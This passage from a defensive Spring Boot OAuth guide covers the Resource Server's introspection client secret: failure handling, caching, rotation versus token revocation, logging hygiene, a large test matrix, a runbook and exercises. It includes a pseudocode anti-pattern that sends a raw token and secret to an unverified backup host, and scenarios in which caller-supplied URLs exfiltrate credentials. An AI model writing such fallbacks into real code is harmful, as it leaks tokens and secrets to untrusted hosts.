Secret version reference: secret-version-7
Last rotation operation: rotation-2026-12
Authentication result: AS 401 (caller authentication)
Credential value: REDACTED
```

Even `secret-version-7` can be internal information; display it only in access-controlled logs.

## 15. 403 Error Case: Caller Recognized but Insufficient Permissions

The AS can restrict an RS by resource, token type, tenant, or access policy. If the credential is right but the caller is not allowed to introspect a given token, the AS may reject or return a restricted result per policy.

Determine via **AS logs/contract**, rather than relying on an assumption that:

```text
AS 403 => token.scope is insufficient  // KHÔNG NHẤT THIẾT
```

For the external API:

- Missing **`orders.read`** on an active token is typically **403 from the RS** due to authorization.
- Missing **caller introspection** permission is an **RS↔AS** issue, not user token scope.
- Do not elevate the caller introspection permission to admin to fix the error.
- If AS policy intentionally blocks out-of-audience tokens, the RS should not try to introspect via an overly broad credential just to read metadata.

## 16. During an AS Outage: A Valid Secret Is Still Not Enough

The introspection client secret can be completely valid while the AS, DNS, TLS proxy, or token store is failing.

### 16.1. Failure Types

| Error | Consequence | Operational handling |
| --- | --- | --- |
| Wrong secret | AS caller authentication fails | Fix config/rotate; do not skip authentication |
| Caller lacks permission | AS denies introspection | Review AS–RS policy |
| AS HTTP 500/503 | Cannot verify new tokens | Timeout/bulkhead/circuit breaker, fail closed |
| DNS/network timeout | No trusted response | Bounded retries; do not default to ALLOW |
| TLS trust error | Cannot authenticate AS | Fix trust/certificate; do not disable verification |
| Malformed introspection JSON | No schema-compliant metadata | Do not create principal |
| Expired `active:true` cache TTL | No longer sufficiently fresh proof | Revalidate or reject |
| New local authoritative deny | Token blocked despite old AS active cache | Deny takes precedence |

### 16.2. Fail Closed Does Not Mean Always Returning HTTP 401

If a token is genuinely inactive, the RS typically returns 401. But if the AS loses connectivity and there is no valid metadata, returning **503 Service Unavailable** per API policy may be needed to reflect a dependency failure. Default Spring Security may map exceptions by filter/handler depending on version; 503 requires appropriate exception classification.

**Whether returning 401 or 503, never grant access without valid verification proof.** Do not create a fake admin principal when the AS fails.

### 16.3. Do Not Reuse the Secret by Falling Back to an Unverified AS

An anti-pattern:

```text
AS_PRIMARY timeout
    -> retry POST token + RS client secret
       to https://introspection-backup-unverified.example
```

If the backup is not a verified AS endpoint in trusted configuration, both the raw token and secret may leak. Only use endpoints recognized by the AS/operations team, with clear TLS, caller auth, and failover policies.

## 17. Introspection Caching and Secret Rotation

Introspection caching involves two different kinds of state:

1. **Token metadata cache**: token T `active=true`, `scope`, `aud`, `exp`...
2. **Caller credential state**: whether the RS is using secret version A or B.

Do not confuse them with each other.

### 17.1. Secret Rotation Does Not Automatically Invalidate Token Cache

Changing `client-secret` at the RS does not by default:

- Revoke an active AT at the AS.
- Clear the `active:true` metadata cache.
- Change the token's `audience`/`scope`.
- Prevent stale cached allows after AS revocation.

If the AS has a policy returning different metadata per caller, changing caller ID/permissions requires considering **cache namespace/invalidation**; do not keep using cache created under a broader-permission caller after switching to a narrower caller.

### 17.2. Cache Key Must Account for Trusted Context

Pseudocode:

```text
tokenFingerprint = HMAC(cacheSecretKey, rawToken)

cacheKey = (
    configuredIssuer,
    introspectionCallerOrResourceContext,
    tokenFingerprint
)

if authoritativeDenyOverlay.contains(cacheKey):
    DENY

metadata = cachedIntrospectionMetadataIfStillValid(cacheKey)
if metadata missing:
    metadata = introspectAtTrustedAS(rawToken, configuredCallerCredential)
```

Do not use raw tokens as metric labels/log keys. Do not allow metadata fetched by Billing's caller to be used as an authorization conclusion for Orders.

### 17.3. Cache TTL and Revocation

If introspection returns `exp`:

```text
remaining = max(0, exp - trustedNowUnixSeconds - smallSkewMargin)
positiveCacheTtl = min(configuredMaxTtl, remaining)
```

An access token can be revoked earlier than `exp`. Thus caching `active:true` for too long still carries risk. Meeting the revoke-to-deny SLO may require short TTLs, push invalidation, or an authoritative deny overlay.

**A secret error is no reason to allow keeping an active cache indefinitely.** When the AS cannot perform fresh verification, only use cache that is **still within policy** or fail closed.

## 18. Coordinating Secret Rotation with Access Token Revocation

Two activities must be distinguished:

| Action | Target | Effect |
| --- | --- | --- |
| **Rotate introspection client secret** | RS's credential when calling AS | Stops caller from using old secret once disabled |
| **Revoke access token** | OAuth credential used to call API | AS treats token as inactive per policy |
| **Revoke refresh token/grant** | Ability to issue new tokens | Prevents refresh/token issuance per AS policy |
| **Rotate client secret of token-issuing OAuth client** | Credential used to request tokens | Stops old client auth; does not automatically revoke AT |
| **Rotate DPoP/mTLS key/cert** | Proof holder of sender-constrained token | May require issuing a new AT bound to the new key |

If a raw access token is leaked, **rotating only the introspection secret does not block an attacker from using that token at the RS**. You must evaluate and revoke the AT/RT/grant per incident policy, and also check cache propagation at the RS.

If the introspection secret is leaked, **revoking only one AT** does not invalidate the RS→AS credential. Handle the caller credential separately.

## 19. Multi-Resource and Multi-Issuer: Separating Secrets

An organization has:

```text
Orders RS  -> AS-A introspection
Billing RS -> AS-A introspection
HR RS      -> AS-B introspection
```

Recommendations:

- Each RS/workload has its **own caller ID and secret** if supported by the AS.
- Each AS has separately configured endpoints and TLS trust.
- Do not share secrets between AS-A and AS-B.
- Only route to registered endpoints; an opaque token does not itself carry a trusted issuer.
- Namespace token metadata caches by issuer/caller/resource.
- Introspection responses are checked by the RS for audience and scope per individual API.
- Separate production/staging.

### 19.1. One RS Receiving Tokens from Multiple ASs

When an RS supports multiple issuers, an **introspection credential** may only be valid at one AS. If the design needs to select an introspector per tenant/route, select only from a **trusted registry**. Do not accept `X-Introspection-Url` or `iss` self-declared by the caller to send token+secret to arbitrary hosts.

### 19.2. Shared Secrets Increase Blast Radius

Sharing a caller credential looks simple:

```text
All RS -> AS using "shared-admin-client"
```

However, compromising one instance can expand introspection permissions to tokens of many APIs. Least privilege and per-caller auditing help reduce incident scope and support rotation without affecting the whole system.

## 20. Storing Secrets in HTTP Clients, TLS Termination, and Proxies

### 20.1. HTTP Client Configuration Can Hold Secrets in Memory

Even without committing secrets to Git, an HTTP client bean still holds credentials in memory:

- Heap dumps can contain the secret string.
- Debuggers with process access can inspect variables.
- Error reporters can send context externally.
- Container runtime admins can read environment variables.
- Proxies can log outbound Authorization headers if misconfigured.

Therefore, **least privilege on processes, dumps, debugging, and monitoring** is required, not just encrypting config files.

### 20.2. Reverse Proxy in Front of AS

If the AS sits behind a proxy:

```text
Spring RS --TLS--> AS Gateway --protected internal channel--> AS
```

The AS Gateway can see the `Authorization: Basic ...` header and `token=...` body. You must:

- Redact Basic Authorization and raw tokens in gateway logs.
- Never follow redirects to untrusted hosts.
- Protect the gateway→AS channel and trust boundaries.
- Set rate limits/concurrency and audit caller IDs.
- Avoid exposing unnecessary introspection response metadata.

### 20.3. Do Not Trust Forwarded Headers to Choose the AS

`X-Forwarded-Host`/`X-Forwarded-Proto` from client requests to the RS must not be used to construct the AS introspection URL. The AS endpoint must be pinned in trusted configuration.

## 21. Safe Sample Code: Do Not Expose Secrets in Health/Debug

An actuator/diagnostics endpoint should not return:

```json
{
  "introspectionUri": "https://auth.example/oauth2/introspect",
  "clientId": "orders-resource-server",
  "clientSecret": "REAL_SECRET_HERE"
}
```

A safer status payload, if truly needed:

```json
{
  "oauthResourceServer": "opaque",
  "introspectionConfigurationPresent": true,
  "lastDependencyCheck": "SUCCESS",
  "callerIdentity": "orders-resource-server",
  "secretValue": "REDACTED"
}
```

Even the client ID/AS endpoint may be considered internal metadata; decide disclosure level based on caller permissions.

### 21.1. Do Not Use `toString()` on the Entire Config

A custom configuration object containing a `clientSecret` field can easily leak the secret via Lombok `@ToString` or direct logging.

Wrong:

```java
// Không dùng cách này:
log.info("OAuth introspection config = {}", configuration);
```

Instead:

```java
log.info(
    "Opaque introspection configured for callerId={} targetHost={}",
    safeCallerId,
    configuredTrustedAsHost
);
```

**Do not log secrets, Basic headers, raw Bearer tokens, or full request bodies.** If a secret version is needed, use an authorized reference, never print the value.

## 22. Testing Configuration and Credentials

At least three testing layers should be separated.

### 22.1. Property Configuration and Secret Injection

Verify:

- `introspection-uri`, `client-id`, and `client-secret` pick up the right profile.
- Secret injection from vault/env actually takes effect at runtime.
- If the secret is missing, configuration **does not silently create a principal for every token**.
- Runtime does not print secrets at startup/debug.
- Staging/prod credentials are not used by mistake.
- Secret sources have appropriate RBAC and a rotation strategy.

### 22.2. Contract Test with Mock AS

Use a mock endpoint in an authorized test environment:

```http
POST /oauth2/introspect HTTP/1.1
Host: auth-mock.test
Authorization: Basic <synthetic-test-credentials>
Content-Type: application/x-www-form-urlencoded

token=opq_SYNTHETIC_TEST_TOKEN
```

The mock AS checks:

1. Basic Authorization is present per contract.
2. RS uses **synthetic test** ID/secret, not production credentials.
3. HTTP request uses POST and proper encoding.
4. Token form parameter is sent to the right endpoint.
5. Wrong secret → AS returns 401.
6. Valid secret + active token → AS returns metadata.
7. Valid secret + inactive token → `active:false`.
8. AS 500/timeout → RS does not grant access.

### 22.3. End-to-End Security Test

Call the protected Orders route with synthetic tokens:

- Active token, right audience, and `orders.read` → proceed to domain authorization.
- Active, wrong audience → reject.
- Active, missing scope → 403.
- Active, right scope but different tenant → reject.
- Revoked token → 401.
- AS timeout + expired cache → do not ALLOW.
- Rotation A→B → only B works after A is disabled.
- Multi-replica → all instances use B.
- AS 401 due to old secret → do not misattribute as expired user token.

**A test that only mocks `OpaqueTokenIntrospector` returning a principal does not test the actual HTTP Basic path and secret.** Conversely, a test that only sends a successful introspection POST has not yet tested route/object authorization.

## 23. Comprehensive Test Matrix

| ID | Scenario | Expected result |
| --- | --- | --- |
| 01 | Config missing `introspection-uri` | Startup/validation fails or route protection cannot be bypassed |
| 02 | Config missing `client-id` | Does not impersonate an anonymous client on protected routes |
| 03 | Config missing `client-secret` | No assumption that an empty credential is permitted |
| 04 | Secret retrieved from vault with right identity | RS introspection is authenticated |
| 05 | Secret in committed `application.yml` | Secret scanning blocks it |
| 06 | Secret in container image | Supply-chain check detects it |
| 07 | Secret in CI stdout | Log redaction check detects it |
| 08 | Secret in Actuator `/env` | Endpoint protected/masked per policy |
| 09 | Secret in config `toString()` | Logging test blocks it |
| 10 | Introspection URL uses HTTP outside dev environment | Security config review blocks it |
| 11 | AS TLS certificate wrong hostname | RS rejects; does not disable TLS verify |
| 12 | AS URI self-declared by HTTP caller | RS does not send token/secret to that URL |
| 13 | AS redirects to another host | Does not leak Basic header or token |
| 14 | Wrong caller ID | AS rejects |
| 15 | Wrong caller secret | AS rejects |
| 16 | Expired/rotated caller secret | AS 401, RS fails closed |
| 17 | AS requires mTLS but RS sends Basic | Test detects method mismatch |
| 18 | AS requires `private_key_jwt` | Config/custom introspector matches profile |
| 19 | AS uses `client_secret_post` in contract | Does not use default Basic and skip checking |
| 20 | Client secret contains special characters | Basic encoding conforms to library/contract |
| 21 | AS returns HTTP 200 + `active:true` | RS checks aud/scope/object |
| 22 | AS returns HTTP 200 + `active:false` | Token is rejected |
| 23 | AS returns HTTP 200 + `active:"true"` | Does not coerce to active |
| 24 | AS returns missing `active` | Does not create authenticated principal |
| 25 | AS returns token with wrong audience | Orders rejects |
| 26 | Token scope `orders.readall` differs from `orders.read` | Exact scope check rejects |
| 27 | Right scope but different tenant | Domain policy rejects |
| 28 | AS 401 due to caller secret while token may be active | Does not misreport user token revoked |
| 29 | AS 403 due to caller lacking introspection permission | Does not elevate caller to admin |
| 30 | AS 500 | RS does not fail open |
| 31 | AS timeout | RS does not assume token is active |
| 32 | TLS trust failure | Does not send credential over untrusted connection |
| 33 | Network proxy logs Basic header | Redaction test detects it |
| 34 | AS introspection caller has permission to view Billing tokens | Least-privilege review detects it |
| 35 | Orders secret used at Billing RS | Credential isolation test detects it |
| 36 | Dev AS secret used in prod | Caller/issuer mismatch detected |
| 37 | Rotation AS accepts A+B, RS uses A | Works during window |
| 38 | Rotation AS accepts A+B, RS uses B | Works during window |
| 39 | A disabled, replica still uses A | 401 caller auth, rollout alert |
| 40 | A disabled, all RSs use B | Introspection continues succeeding |
| 41 | Secret Manager updated but old process env remains | Reload/restart policy tested |
| 42 | Secret B injected but custom introspector keeps A | Test detects config wiring/caching issue |
| 43 | AS allows only one secret, no overlap | No zero-downtime promise; rollback plan exists |
| 44 | Secret A leaked in logs | Disable/rotate per incident policy |
| 45 | Secret rotation does not revoke AT | Test distinguishes two lifecycles |
| 46 | AT leaked while secret intact | Revoke AT separately; RS denial verified |
| 47 | `active:true` cache past `exp` | Cache does not extend token |
| 48 | Revoke AT while cache still active | Measure revoke-to-deny SLO |
| 49 | Old active introspection arrives after deny event | New deny still wins |
| 50 | AS outage + expired cache | RS does not ALLOW |
| 51 | Token cache belonging to issuer A used for B | Not used across contexts |
| 52 | Token cache under old caller with broader permission | Invalidate/separate namespace when changing caller |
| 53 | Multi-resource RS shares one admin credential | Security review warns of blast radius |
| 54 | AS introspection response metadata contains unnecessary PII | Data minimization applied |
| 55 | HTTP response sends raw token/Basic secret | Redaction test blocks it |
| 56 | Secret rotation audit log contains old secret | Redaction test blocks it |
| 57 | Test fixture contains production credential | Test setup blocked |
| 58 | RS loses secret due to vault outage | Fail closed; do not create fake principal |
| 59 | Client tries using RS client ID/secret to call protected Orders API | Does not become a bearer user credential |
| 60 | AS 200 + active true but DPoP-bound missing proof | RS rejects per sender constraint |
| 61 | mTLS-bound token sent with different cert | RS rejects binding mismatch |
| 62 | RS logs raw `Authorization: Bearer ...` | Security test detects it |
| 63 | HTTP client retries infinitely on AS 401 | Backoff/alert, no storm |
| 64 | Secret A rolled back after being marked compromised | Security policy prevents reuse |
| 65 | An AS caller has revoke permission though only introspection needed | Least-privilege check blocks it |
| 66 | Spring Boot custom introspector replaces auto-config without using declared secret | Contract test detects it |
| 67 | An RS returns 200 healthy while introspection credential is wrong | Health readiness and business auth metrics reflect issue |
| 68 | Token/secret sent to unexpected redirect | HTTP client does not forward credential outside trust |
| 69 | AS reverse proxy logs `token=...` body | Sensitive data redaction |
| 70 | Incident controller reports rotated while old pod hasn't switched to B | Multi-replica verification detects it |

Tests must use **synthetic tokens and test credentials** on authorized endpoints. Do not send real tokens/secrets to mock servers or public tools to "test if they still work".

## 24. Symptom-Based Diagnostic Runbook

### 24.1. Every Request to Orders Returns 401 Immediately After Deploy

**Possibilities:** wrong RS client secret, wrong AS URI, Spring custom introspector not picking up config, or every token is genuinely inactive.

Order:

1. Check AS introspection **caller authentication 401** metrics.
2. Check client ID, secret version reference, and deployment revision **without printing the secret**.
3. Check AS URI/environment.
4. Check runtime config binding and custom `OpaqueTokenIntrospector`.
5. Use a safe test token/AS logs to distinguish caller auth from token status.
6. Restore the right credential while staying fail closed.

### 24.2. One Pod Fails with 401, Another Pod Is Normal

**Possibility:** rolling rotation incomplete; old pod retains secret A.

Handling:

- Compare deployment/secret revisions; do not compare plaintext secrets via logs.
- Check pod restart/hot reload semantics.
- Drain/restart the old instance per procedure.
- Verify all replicas with B before confirming rotation completion.
- Do not re-enable compromised A just to keep an old pod working.

### 24.3. AS Returns 403 Only for Tokens Belonging to One Resource

**Possibility:** the Orders caller lacks permission to introspect Billing/another tenant's tokens, or AS policy filters metadata.

Verify the exact resource/audience. **Do not increase caller permissions to all tokens** if the token should not be accepted by Orders in the first place.

### 24.4. Introspection Latency Increases After Enabling Audit

**Possibilities:** AS overload, extra network hop, slow tracing, or constrained connection pool.

How to handle:

- Measure connect/response latency, AS status, and QPS.
- Inspect HTTP client pool/bulkhead.
- Apply finite cache TTL compliant with `exp` and revocation SLO if appropriate.
- Bound retries and optimize AS capacity.
- Do not drop authentication or use infinite caching.

### 24.5. Secret Rotation Succeeds Yet Revoked Tokens Can Still Call the API

**Possibility:** **two independent issues**. Secret rotation proves the RS can authenticate with the AS; however, the RS still holds an `active:true` cache or has a gateway bypass.

Handling:

- Check AS token state.
- Check cache TTL/invalidation and actual route.
- Check every Resource Server/region.
- Measure revoke-to-deny; do not treat secret rotation as proof of inactive tokens.

## 25. Hands-On Exercise from Configuration to Rotation

Context:

```text
Spring Orders Resource Server:
  https://api.orders.example

Authorization Server:
  https://auth.example

Introspection caller:
  orders-resource-server

Resource audience:
  https://api.orders.example

Route:
  GET /api/orders/{id} => orders.read
```

### Exercise 1 — Provision Caller Credential

Register `orders-resource-server` at the AS with the proper client auth method and introspection permission. Store the secret in an access-controlled vault; note the reference for deployment.

### Exercise 2 — Configure Spring Boot

```yaml
spring:
  security:
    oauth2:
      resourceserver:
        opaquetoken:
          introspection-uri: https://auth.example/oauth2/introspect
          client-id: orders-resource-server
          client-secret: ${OAUTH_INTROSPECTION_CLIENT_SECRET}
```

### Exercise 3 — Test Valid Token

Mock AS or dev AS returns `active:true`, Orders `aud`, `scope=orders.read`. RS proceeds to check permissions for `ord-123`; only returns 200 if domain policy permits.

### Exercise 4 — Test Wrong Caller Secret

Intentionally use a wrong synthetic secret in the test. The AS must reject the caller; RS **does not create a valid principal**. Watch AS 401 metrics instead of reporting all user tokens revoked.

### Exercise 5 — Test Wrong Audience

AS returns `active:true` but Billing `aud`. **Orders must reject** even when the RS's secret is valid and the token has `orders.read`.

### Exercise 6 — Test Outage

Simulate an AS timeout. If no valid policy-compliant cache exists, RS **does not ALLOW**. Verify dependency errors are logged separately without logging the secret.

### Exercise 7 — Test Rotation A→B

1. AS provisions B and keeps A during the overlap window (if supported).
2. Canary RS uses B.
3. Roll out B to all replicas.
4. Verify introspection and API policies.
5. Disable A.
6. Simulate an old pod using A and observe AS caller-auth 401.
7. Verify no plaintext secrets appear in logs/metrics.

### Exercise 8 — Test Secret Leak

Simulate a **test credential** being written to a mock log. The detector must alert using a reference/fingerprint; the disable/rotate, copy-cleanup, and audit procedures must run without putting real credentials in tickets.

### Exercise 9 — Test Token Revocation Separate Lifecycle

Keep B valid for the RS while revoking an AT. Fresh introspection returns `active:false`, and the RS rejects the old token. This is proof of **AS token state**, distinct from secret rotation proof.

### Exercise 10 — Conclude with Evidence

Cross-check:

- RS caller auth works with B.
- A has been disabled per policy.
- No pod/region still depends on A.
- Active and inactive tokens are properly distinguished.
- RS checks audience/scope/object.
- Secrets are not leaked in logs, config, or CI.
- AS errors make RS fail closed.
- Revoke-to-deny meets target.

## 26. Production Checklist for Introspection Client Secret

1. **Clearly define the credential:** the RS's secret when calling the AS, not an access token or SPA secret.
2. **Register a dedicated RS caller** at the AS and use the right authentication method.
3. **Restrict introspection permissions** by resource/client/issuer when supported by the AS.
4. **Do not use an AS admin secret** for routine introspection tasks.
5. **Properly configure the three properties** `introspection-uri`, `client-id`, and `client-secret`.
6. **Separate environments** development, staging, production and separate secrets per RS.
7. **Fetch secrets from a managed security source**, never hardcode/commit.
8. **Protect runtime/environment/secret mounts**, RBAC, and encryption at rest.
9. **TLS hostname/certificate verification** must work; never send credentials over HTTP.
10. **Do not let requests/opaque tokens specify the AS endpoint**; prevent SSRF/token exfiltration.
11. **Do not manually construct Basic headers without standard encoding**; use a tested HTTP client.
12. **Do not forward Basic secrets on redirects** away from the trusted AS.
13. **Custom introspectors must use the right credentials**; do not bypass Boot auto-config and forget the secret.
14. **Distinguish caller auth 401/403 from token `active:false`**.
15. **Never fail open** on AS outage, TLS error, or expired cache.
16. **Apply timeout/retry/bulkhead** appropriate to latency/SLO.
17. **Do not log secrets, Basic headers, raw Bearer tokens**, or full introspection requests.
18. **Protect Actuator/debug/config dumps** and secret version references.
19. **Verify audience/scope/tenant/object** after the token is introspected.
20. **Have finite caching and a revocation-aware policy** if higher throughput is needed.
21. **Rotation A→B has an overlap/rollout plan** matching AS capability.
22. **Do not assume secrets auto hot-reload** when Kubernetes Secrets/env change.
23. **Monitor all replicas/regions** and AS caller-auth failures during rotation.
24. **Have an emergency secret compromise playbook**; never reuse leaked A.
25. **Do not confuse secret rotation with token revocation**.
26. **Test the actual HTTP contract** with synthetic credentials beyond mock `Authentication`.
27. **Separate multi-issuer/multi-RS caller identities** and cache namespaces.
28. **Audit secret provisioning/reading/rotation/disablement** and limit retention.
29. **Measure the revoke-to-deny SLO** of access tokens independently of secret existence.
30. **Review against specific Spring Security and AS versions** before production.

**Conclusion:** In a **Spring Boot Resource Server using opaque access tokens**, `client-secret` under `spring.security.oauth2.resourceserver.opaquetoken` is the credential **for the Resource Server to authenticate with the Authorization Server when calling the RFC 7662 introspection endpoint**. It protects an important trust boundary: the AS only provides token metadata to a recognized caller authorized to query. Successfully configuring the secret **does not automatically make tokens active**, **does not replace audience/scope/object authorization**, and **does not automatically guarantee revocation or cache correctness**. A secure implementation requires **secret management, TLS, least privilege, A→B rotation, credential-free observability, fail closed, and end-to-end testing** to properly verify both the RS→AS relationship and the permissions a token grants at the RS.

### References

- **RFC 6749 — The OAuth 2.0 Authorization Framework:** client authentication, confidential/public clients, access and refresh tokens.
- **RFC 6750 — OAuth 2.0 Bearer Token Usage:** Bearer tokens in Resource Server requests and error handling.
- **RFC 7662 — OAuth 2.0 Token Introspection:** protected introspection endpoint, caller auth, `active`, and token metadata.
- **RFC 7009 — OAuth 2.0 Token Revocation:** revoking access/refresh tokens and result semantics.
- **RFC 8707 — Resource Indicators for OAuth 2.0:** token audience/resource.
- **RFC 8705 — OAuth 2.0 Mutual-TLS Client Authentication and Certificate-Bound Access Tokens:** mTLS client options and token binding.
- **RFC 9449 — OAuth 2.0 Demonstrating Proof of Possession (DPoP):** sender-constrained access tokens.
- **RFC 9700 — Best Current Practice for OAuth 2.0 Security:** principles for protecting tokens/refresh tokens.
- **RFC 9701 — OAuth 2.0 Token Introspection with JWT Response:** JWT introspection response profile if used by AS and RS.
- **Spring Security Reference — OAuth 2.0 Resource Server / Opaque Tokens:** introspection configuration and `OpaqueTokenIntrospector`.
- **Spring Boot Reference — OAuth 2.0 Resource Server Auto-configuration:** `spring.security.oauth2.resourceserver.opaquetoken` properties.
- **OWASP Secrets Management Cheat Sheet:** provisioning, access control, storage, and rotation of secrets.
- **OWASP Logging Cheat Sheet:** avoiding leaks of secrets/tokens via logs and tracing.
- **OWASP API Security Top 10:** resource authorization and API access control.
